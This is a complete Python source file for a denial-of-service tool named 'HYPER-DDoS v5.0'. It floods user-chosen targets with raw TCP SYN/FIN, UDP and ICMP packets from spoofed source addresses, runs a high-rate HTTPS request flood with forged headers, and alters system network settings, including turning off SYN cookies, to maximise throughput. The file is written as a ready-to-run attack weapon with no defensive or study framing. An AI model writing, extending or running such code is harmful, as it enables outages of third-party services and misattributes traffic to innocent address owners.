#!/usr/bin/env python3
import argparse
import asyncio
import ctypes
import logging
import multiprocessing
import os
import platform
import queue
import random
import socket
import ssl
import struct
import sys
import time
from concurrent.futures import ThreadPoolExecutor
from functools import partial

import numpy as np
import psutil
from aiohttp import ClientSession, ClientTimeout, TCPConnector
from scapy.layers.inet import ICMP, IP, TCP, UDP

# Global Configuration
MAX_PACKET_RATE_DEFAULT = {'Linux': 100_000_000,
                           'Windows': 20_000_000}  # Increased defaults
MAX_BANDWIDTH_DEFAULT = {'Linux': 200_000,
                         'Windows': 50_000}           # Increased bandwidth
# Larger buffer pools
BUFFER_POOL_SIZE = {'Linux': 100_000, 'Windows': 50_000}
# More aggressive SYN ratio
SYN_FIN_RATIO_DEFAULT = 0.95
USER_AGENTS = [                                                         # Expanded User-Agent pool
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Android 14; Mobile; rv:125.0) Gecko/125.0 Firefox/125.0',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Safari/17.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko',
]
CIDR_POOL = [                                                           # Expanded CIDR pool
    ("192.168.0.0", 16), ("10.0.0.0", 8), ("172.16.0.0", 12),
    ("203.0.113.0", 24), ("198.51.100.0", 24), ("100.64.0.0", 10),
    ("45.0.0.0", 8), ("104.16.0.0", 12), ("23.0.0.0", 9),
    ("141.101.64.0", 18), ("162.158.0.0", 15),
]
MTU = 1500
JUMBO_MTU = 9000

# Logging Configuration
logging.basicConfig(level=logging.INFO,
                    format='%(asctime)s [%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# OS Detection
os_name = platform.system()

# Linux-specific low-level optimizations
if os_name == "Linux":
    libc = ctypes.CDLL("libc.so.6")
    libc.sendmmsg.argtypes = [ctypes.c_int, ctypes.POINTER(
        ctypes.c_void_p), ctypes.c_uint, ctypes.c_int]
    libc.sendmmsg.restype = ctypes.c_int

    class struct_iovec(ctypes.Structure):
        _fields_ = [("iov_base", ctypes.c_void_p),
                    ("iov_len", ctypes.c_size_t)]

    class struct_msghdr(ctypes.Structure):
        _fields_ = [
            ("msg_name", ctypes.c_void_p), ("msg_namelen", ctypes.c_uint32),
            ("msg_iov", ctypes.POINTER(struct_iovec)
             ), ("msg_iovlen", ctypes.c_size_t),
            ("msg_control", ctypes.c_void_p), ("msg_controllen", ctypes.c_size_t),
            ("msg_flags", ctypes.c_int),
        ]

    class struct_mmsghdr(ctypes.Structure):
        _fields_ = [("msg_hdr", struct_msghdr), ("msg_len", ctypes.c_uint32)]


class AtomicCounter:
    def __init__(self):
        self._value = multiprocessing.Value('L', 0)
        self._lock = multiprocessing.Lock()

    def inc(self, n=1):
        with self._lock:
            self._value.value += n

    @property
    def value(self):
        with self._lock:
            return self._value.value


class ProtocolEngine:
    def __init__(self, target_str, port, protocol, syn_fin_ratio, max_rate, max_bandwidth, interface, intensity, os_name):
        self.target_domains = [t.strip() for t in target_str.split(',')]
        self.targets_ip = [socket.gethostbyname(
            t) for t in self.target_domains]
        self.port = port
        self.protocol = protocol.upper()
        self.syn_fin_ratio = syn_fin_ratio
        self.max_rate = max_rate
        self.max_bandwidth = max_bandwidth
        self.interface = interface
        self.intensity = intensity
        self.counter = AtomicCounter()
        self.running = multiprocessing.Value(ctypes.c_bool, True)
        self.avg_packet_size = 512
        cpu_count = os.cpu_count() or 1
        self.executor = ThreadPoolExecutor(
            max_workers=cpu_count * 4)  # Increased workers
        self.buffer_lock = asyncio.Lock()
        self.packet_queue = queue.Queue(maxsize=BUFFER_POOL_SIZE[os_name])
        self.os_name = os_name
        # Optimized batch sizes
        self.batch_size = 500 if os_name == "Linux" else 100
        # Set MTU before creating buffers
        self.mtu = self._detect_mtu(os_name)
        # Create buffers after MTU is set
        self.buffers = self._create_buffers(os_name)
        self.rate_limiter = asyncio.Semaphore(
            max_rate // 500)             # Finer rate control

    def _detect_mtu(self, os_name):
        if os_name == "Linux":
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                    s.connect((self.targets_ip[0], 80))
                    mtu = s.getsockopt(socket.IPPROTO_IP, 14)
                return min(mtu, JUMBO_MTU)
            except:
                return MTU
        return MTU

    def _ip_from_cidr(self):
        base_ip, mask = random.choice(CIDR_POOL)
        base = struct.unpack("!I", socket.inet_aton(base_ip))[0]
        shift = 32 - mask
        rand = random.randint(1, (1 << shift) - 2)
        return socket.inet_ntoa(struct.pack("!I", base + rand))

    def _create_packet(self, jumbo=False):
        src_ip = self._ip_from_cidr()
        dst_ip = random.choice(self.targets_ip)
        pkt_size = self.mtu if not jumbo else JUMBO_MTU
        ttl = random.randint(32, 255)  # Wider TTL range

        if self.protocol == 'TCP':
            pkt = IP(src=src_ip, dst=dst_ip, ttl=ttl)/TCP(
                sport=random.randint(1024, 65535), dport=self.port,
                flags='S' if random.random() < self.syn_fin_ratio else 'FA',
                seq=random.randint(0, 0xffffffff), ack=random.randint(0, 0xffffffff),
                window=random.randint(8192, 65535), options=[('MSS', 1460), ('NOP', None), ('Timestamp', (int(time.time()), 0))]
            )/os.urandom(random.randint(128, pkt_size - 40))
        elif self.protocol == 'UDP':
            pkt = IP(src=src_ip, dst=dst_ip, ttl=ttl)/UDP(
                sport=random.randint(1024, 65535), dport=self.port
            )/os.urandom(random.randint(256, pkt_size - 28))
        elif self.protocol == 'ICMP':
            pkt = IP(src=src_ip, dst=dst_ip, ttl=ttl)/ICMP(
                type=random.choice([3, 8, 11, 13]), code=random.randint(0, 15)
            )/os.urandom(random.randint(512, pkt_size - 28))
        return bytes(pkt)

    def _create_buffers(self, os_name):
        buffers = []
        for _ in range(BUFFER_POOL_SIZE[os_name] // 2):  # Initial fill
            pkt = self._create_packet()
            buffers.append(pkt)
            self.packet_queue.put(pkt)
        self.avg_packet_size = sum(
            len(p) for p in buffers) // (BUFFER_POOL_SIZE[os_name] // 2)
        return buffers

    async def _refill_buffers(self):
        while self.running.value:
            async with self.buffer_lock:
                target_fill = BUFFER_POOL_SIZE[self.os_name] * 0.75
                if self.packet_queue.qsize() < target_fill:
                    refill_count = int(target_fill - self.packet_queue.qsize())
                    new_buffers = await asyncio.get_event_loop().run_in_executor(
                        self.executor, lambda: [self._create_packet(
                            random.random() < 0.1) for _ in range(refill_count)]
                    )
                    for pkt in new_buffers:
                        try:
                            self.packet_queue.put_nowait(pkt)
                        except queue.Full:
                            break
            await asyncio.sleep(0.02)  # Faster refill cycle

    def _raw_socket(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        if self.os_name == "Linux":
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF,
                         2**32 - 1)  # Max buffer
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
            s.setsockopt(socket.SOL_SOCKET, 35, 1)  # SO_BUSY_POLL
            s.setsockopt(socket.IPPROTO_IP, 10, 0)  # IP_MTU_DISCOVER off
            if self.interface:
                s.bind((self.interface, 0))
        else:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2**30)
        return s

    async def _hyper_sender(self):
        s = self._raw_socket()
        fd = s.fileno() if self.os_name == "Linux" else None

        while self.running.value:
            async with self.rate_limiter:
                packets = []
                for _ in range(self.batch_size):
                    try:
                        pkt = self.packet_queue.get_nowait()
                        packets.append(pkt)
                    except queue.Empty:
                        break
                if not packets:
                    await asyncio.sleep(0.001)
                    continue

                if self.os_name == "Linux":
                    mmsgs = []
                    for pkt in packets:
                        iov = struct_iovec(iov_base=ctypes.cast(
                            pkt, ctypes.c_void_p), iov_len=len(pkt))
                        msg = struct_msghdr(
                            msg_iov=ctypes.byref(iov), msg_iovlen=1)
                        mmsg = struct_mmsghdr(msg_hdr=msg)
                        mmsgs.append(mmsg)
                    mmsgs_array = (struct_mmsghdr * len(mmsgs))(*mmsgs)
                    res = libc.sendmmsg(fd, mmsgs_array, len(mmsgs), 0)
                    if res == -1:
                        errno = ctypes.get_errno()
                        logger.error(f"sendmmsg failed: {errno}")
                    else:
                        self.counter.inc(res)
                else:
                    for pkt in packets:
                        try:
                            s.sendto(pkt, (random.choice(self.targets_ip), 0))
                            self.counter.inc()
                        except OSError as e:
                            logger.error(f"sendto failed: {e}")
                jitter = np.random.exponential(0.00005)
                await asyncio.sleep(min(jitter / self.intensity.value, 0.005))

    async def _http_tsunami(self):
        ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ssl_ctx.options |= ssl.OP_NO_TLSv1 | ssl.OP_NO_TLSv1_1
        ssl_ctx.set_alpn_protocols(['h2', 'http/1.1'])
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE

        timeout = ClientTimeout(total=0.5, connect=0.05, sock_connect=0.05)
        connector = TCPConnector(limit=0, ssl=ssl_ctx, force_close=True)
        async with ClientSession(connector=connector, timeout=timeout) as session:
            while self.running.value:
                async with self.rate_limiter:
                    try:
                        target_domain = random.choice(self.target_domains)
                        url = f"https://{target_domain}:{self.port}/{''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789-_', k=16))}"
                        method = random.choice(
                            ['GET', 'POST', 'PUT', 'HEAD', 'OPTIONS'])
                        data = os.urandom(random.randint(2048, 16384)) if method in [
                            'POST', 'PUT'] else None
                        headers = {
                            'User-Agent': random.choice(USER_AGENTS),
                            'X-Forwarded-For': self._ip_from_cidr(),
                            'Accept': random.choice(['*/*', 'text/html', 'application/json', 'image/webp']),
                            'Content-Type': random.choice(['application/octet-stream', 'multipart/form-data', 'application/x-www-form-urlencoded']),
                            'Accept-Encoding': random.choice(['gzip', 'br', 'zstd', 'deflate']),
                            'Connection': 'keep-alive',
                            'Range': f'bytes={random.randint(0, 5000000)}-{random.randint(5000001, 10000000)}',
                            'Referer': f"https://{random.choice(['google', 'facebook', 'cloudflare', 'amazon', 'microsoft'])}.com/",
                            'Cache-Control': random.choice(['no-cache', 'max-age=0']),
                        }
                        await session.request(method=method, url=url, data=data, headers=headers)
                        self.counter.inc()
                    except Exception as e:
                        logger.debug(f"HTTP request failed: {e}")
                await asyncio.sleep(np.random.exponential(0.00002) / self.intensity.value)

    async def run(self):
        tasks = [self._refill_buffers()]
        if self.protocol in ['TCP', 'UDP', 'ICMP']:
            tasks.extend([self._hyper_sender()
                         for _ in range(os.cpu_count() or 1)])  # Multi-sender tasks
        elif self.protocol == 'HTTP':
            tasks.extend([self._http_tsunami()
                         # More HTTP tasks
                          for _ in range((os.cpu_count() or 1) * 2)])
        await asyncio.gather(*tasks)


def system_tuner(os_name):
    if os_name == "Linux":
        # Use a set to ensure unique commands
        commands = {
            "net.ipv4.ip_local_port_range='1024 65535'",
            "net.ipv4.tcp_timestamps=0",
            "net.ipv4.tcp_syncookies=0",
            "net.ipv4.tcp_max_syn_backlog=8388608",
            "net.core.somaxconn=8388608",
            "net.core.netdev_max_backlog=5000000",
            "net.ipv4.tcp_rmem='8192 131072 2147483647'",
            "net.ipv4.tcp_wmem='8192 131072 2147483647'",
            "net.core.wmem_max=2147483647",
            "net.core.rmem_max=2147483647",
            "net.ipv4.ip_no_pmtu_disc=1",
            "net.core.default_qdisc=fq",
            "net.ipv4.tcp_congestion_control=bbr",
            "net.ipv4.tcp_mtu_probing=1",
            "net.core.optmem_max=20480000",
        }

        for cmd in commands:
            try:
                result = os.system(f"sysctl -w {cmd}")
                if result != 0:
                    logger.warning(
                        f"Failed to set {cmd}: return code {result}")
            except Exception as e:
                logger.error(f"Error setting {cmd}: {str(e)}")

        try:
            import resource
            if hasattr(resource, 'setrlimit'):
                rlimit_nofile = getattr(resource, 'RLIMIT_NOFILE', None)
                if rlimit_nofile is not None:
                    current_limit = resource.getrlimit(rlimit_nofile)
                    target_limit = (2097152, 2097152)
                    if current_limit != target_limit:
                        resource.setrlimit(rlimit_nofile, target_limit)
                        logger.info(f"RLIMIT_NOFILE set to {target_limit}")
                else:
                    logger.warning("RLIMIT_NOFILE is not available on this platform.")
            else:
                logger.warning("resource.setrlimit is not available on this platform.")
        except Exception as e:
            logger.warning(f"Failed to set RLIMIT_NOFILE: {e}")

    elif os_name == "Windows":
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, "DefaultTTL", 0, winreg.REG_DWORD, 128)
            winreg.SetValueEx(key, "TcpMaxDataRetransmissions",
                              0, winreg.REG_DWORD, 2)
            winreg.SetValueEx(key, "DisableTaskOffload",
                              0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(key, "MaxUserPort", 0, winreg.REG_DWORD, 65534)
            winreg.SetValueEx(key, "TcpTimedWaitDelay",
                              0, winreg.REG_DWORD, 30)
            winreg.CloseKey(key)
            logger.info("Windows registry tuned for network performance.")
        except Exception as e:
            logger.warning(f"Windows tuning failed: {e}")


async def stats_reporter(counter, protocol, avg_size):
    start = time.time()
    last = 0
    while True:
        await asyncio.sleep(0.25)  # Faster updates
        now = counter.value
        elapsed = time.time() - start
        delta = now - last
        mbps = (delta * avg_size * 8) / 1_000_000
        gbps = mbps / 1000
        print(f"\r[{protocol}] {delta:,} pps | {now/elapsed:,.0f} avg pps | {gbps:.2f} Gbps | Queue: {engine.packet_queue.qsize()}", end='')
        last = now


def attack_process(target_str, port, protocol, syn_fin_ratio, max_rate, max_bandwidth, interface, intensity, os_name):
    global engine
    system_tuner(os_name)
    engine = ProtocolEngine(target_str, port, protocol, syn_fin_ratio,
                            max_rate, max_bandwidth, interface, intensity, os_name)

    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    try:
        loop.run_until_complete(asyncio.gather(
            engine.run(),
            stats_reporter(engine.counter, protocol, engine.avg_packet_size)
        ))
    except KeyboardInterrupt:
        engine.running.value = False
    finally:
        loop.close()


def intensity_updater(intensity):
    while True:
        time.sleep(2)
        intensity.value = random.uniform(0.8, 2.0)  # Wider intensity range


def shutdown(workers, updater):
    print("\n[!] Shutting down...")
    for p in workers:
        p.terminate()
    updater.terminate()
    sys.exit(0)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="HYPER-DDoS v5.0 - Ultimate Cross-Platform Edition")
    parser.add_argument("-t", "--target", required=True,
                        help="Target domains or IPs (comma-separated)")
    parser.add_argument("-p", "--port", type=int,
                        required=True, help="Target port")
    parser.add_argument("-P", "--protocol", required=True,
                        choices=['TCP', 'UDP', 'HTTP', 'ICMP'], help="Attack protocol")
    parser.add_argument("-c", "--concurrency", type=int,
                        default=None, help="Worker processes (auto if None)")
    parser.add_argument("--max-rate", type=int,
                        default=MAX_PACKET_RATE_DEFAULT[os_name], help="Max packets/second")
    parser.add_argument("--max-bandwidth", type=int,
                        default=MAX_BANDWIDTH_DEFAULT[os_name], help="Max Mbps")
    parser.add_argument("--syn-ratio", type=float,
                        default=SYN_FIN_RATIO_DEFAULT, help="SYN/FIN ratio for TCP")
    parser.add_argument("-i", "--interface", default="eth0" if os_name ==
                        "Linux" else "Ethernet", help="Network interface")

    args = parser.parse_args()

    intensity = multiprocessing.Value('d', 1.0)
    updater = multiprocessing.Process(
        target=intensity_updater, args=(intensity,))
    updater.start()

    if args.concurrency is None:
        cpu_usage = psutil.cpu_percent(interval=0.5)
        mem = psutil.virtual_memory()
        concurrency_factor = max(
            1, int((os.cpu_count() or 1) * 8 * (1 - cpu_usage/100) * (mem.available / (2**30))))
        # Higher concurrency
        args.concurrency = min(
            512 if os_name == "Linux" else 128, concurrency_factor)

    workers = []
    for _ in range(args.concurrency):
        p = multiprocessing.Process(
            target=attack_process,
            args=(args.target, args.port, args.protocol, args.syn_ratio,
                  args.max_rate, args.max_bandwidth, args.interface, intensity, os_name)
        )
        p.start()
        workers.append(p)

    try:
        for p in workers:
            p.join()
    except KeyboardInterrupt:
        shutdown(workers, updater)
